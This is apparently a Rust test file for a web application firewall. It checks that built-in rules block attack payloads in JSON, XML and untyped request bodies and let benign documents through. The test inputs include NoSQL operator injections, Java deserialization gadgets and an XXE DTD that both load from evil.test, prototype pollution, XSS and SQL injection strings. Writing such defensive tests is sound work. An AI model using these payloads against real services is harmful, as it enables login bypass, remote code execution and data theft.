//! Structures of a JSON or XML body that its parser's arguments lose, or
//! keep only in names, and bodies no processor takes: rules 210017 to
//! 210019 of semantic.conf, which the gateway loads by default.

use std::path::Path;
use wafi_core::waf::{RequestHead, Waf, WafConfig};
use wafi_http_types::HeaderMap;

fn refused(waf: &Waf, uri: &str, content_type: &str, body: &str) -> bool {
    let mut headers = HeaderMap::new();
    headers.insert("host", "app.example".parse().unwrap());
    headers.insert("user-agent", "Mozilla/5.0".parse().unwrap());
    if !content_type.is_empty() {
        headers.insert("content-type", content_type.parse().unwrap());
    }
    headers.insert("content-length", body.len().into());
    let head = RequestHead {
        method: "POST",
        uri,
        version: "HTTP/1.1",
        headers: &headers,
        authority: None,
        peer: "203.0.113.7:5000".parse().unwrap(),
        scope: None,
    };
    waf.check_body(&head, body.as_bytes())
        .is_some_and(|v| !v.detect_only)
}

#[test]
fn structured_body_attacks_are_refused_and_documents_pass() {
    let config = WafConfig {
        crs: None,
        semantic: true,
        before_crs: Vec::new(),
        rules: Vec::new(),
    };
    let waf = Waf::load(&config, 1 << 20, "").expect("the built-in rules");
    const JSON: &str = "application/json";
    for (content_type, body) in [
        (JSON, r#"{"username":{"$ne":null},"password":{"$ne":null}}"#),
        (JSON, r#"{"username":"admin","password":{"$gt":""}}"#),
        (JSON, r#"{"password":{"$regex":".*"}}"#),
        (JSON, r#"{"user":{"$in":["admin","root"]}}"#),
        (JSON, r#"[{"q":{"filter":{"password":{"$ne":1}}}}]"#),
        ("application/x-ndjson", r#"{"password":{"$ne":null}}"#),
        (
            JSON,
            r#"{"@type":"com.sun.rowset.JdbcRowSetImpl","autoCommit":true}"#,
        ),
        (
            JSON,
            r#"["org.springframework.context.support.ClassPathXmlApplicationContext","http://evil.test/x.xml"]"#,
        ),
        (JSON, r#"{"__proto__":{"isAdmin":true}}"#),
        (
            "application/xml",
            r#"<?xml version="1.0"?><!DOCTYPE x SYSTEM "http://evil.test/x.dtd"><x/>"#,
        ),
    ] {
        assert!(refused(&waf, "/api/x", content_type, body), "{body}");
    }
    for (content_type, body) in [
        (
            JSON,
            r#"{"@context":"https://schema.org","@type":"Person","name":"Alex"}"#,
        ),
        (
            JSON,
            r##"{"$schema":"https://json-schema.org/draft/2020-12/schema","$ref":"#/$defs/a"}"##,
        ),
        (
            JSON,
            r#"{"_id":{"$oid":"507f1f77bcf86cd799439011"},"at":{"$date":"2024-01-01T00:00:00Z"}}"#,
        ),
        (
            JSON,
            r#"{"$type":"ImageItem","events":[{"properties":{"$set":{"plan":"pro"}}}]}"#,
        ),
        (JSON, r#"{"note":"use $ne and $gt in MongoDB filters"}"#),
        (
            "application/xml",
            r#"<?xml version="1.0"?><order><item sku="a1">2</item></order>"#,
        ),
    ] {
        assert!(!refused(&waf, "/api/x", content_type, body), "{body}");
    }
}

/// A body with no `Content-Type` is judged whole as well as split into form
/// arguments, with the CRS loaded and without it.
#[test]
fn a_body_no_processor_takes_is_judged_whole() {
    let crs = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../third_party/coreruleset");
    for crs in [None, Some(crs)] {
        let config = WafConfig {
            crs,
            semantic: true,
            before_crs: Vec::new(),
            rules: Vec::new(),
        };
        let waf = Waf::load(&config, 1 << 20, "").expect("the built-in rules");
        // The last is no JSON document for all its braces.
        for body in [
            "<script src=data:,alert(1)>",
            "admin' AND '1'='1",
            "{<script src=data:,alert(1)>}",
        ] {
            assert!(refused(&waf, "/api/x", "", body), "{body}");
        }
        for body in [
            "name=Alex&city=K%C3%B6ln",
            r#"{"event":"page_view","url":"https://app.example/?a=1&b=2"}"#,
            "temperature 21.5 = comfortable & dry",
        ] {
            assert!(!refused(&waf, "/api/x", "", body), "{body}");
        }
    }
}
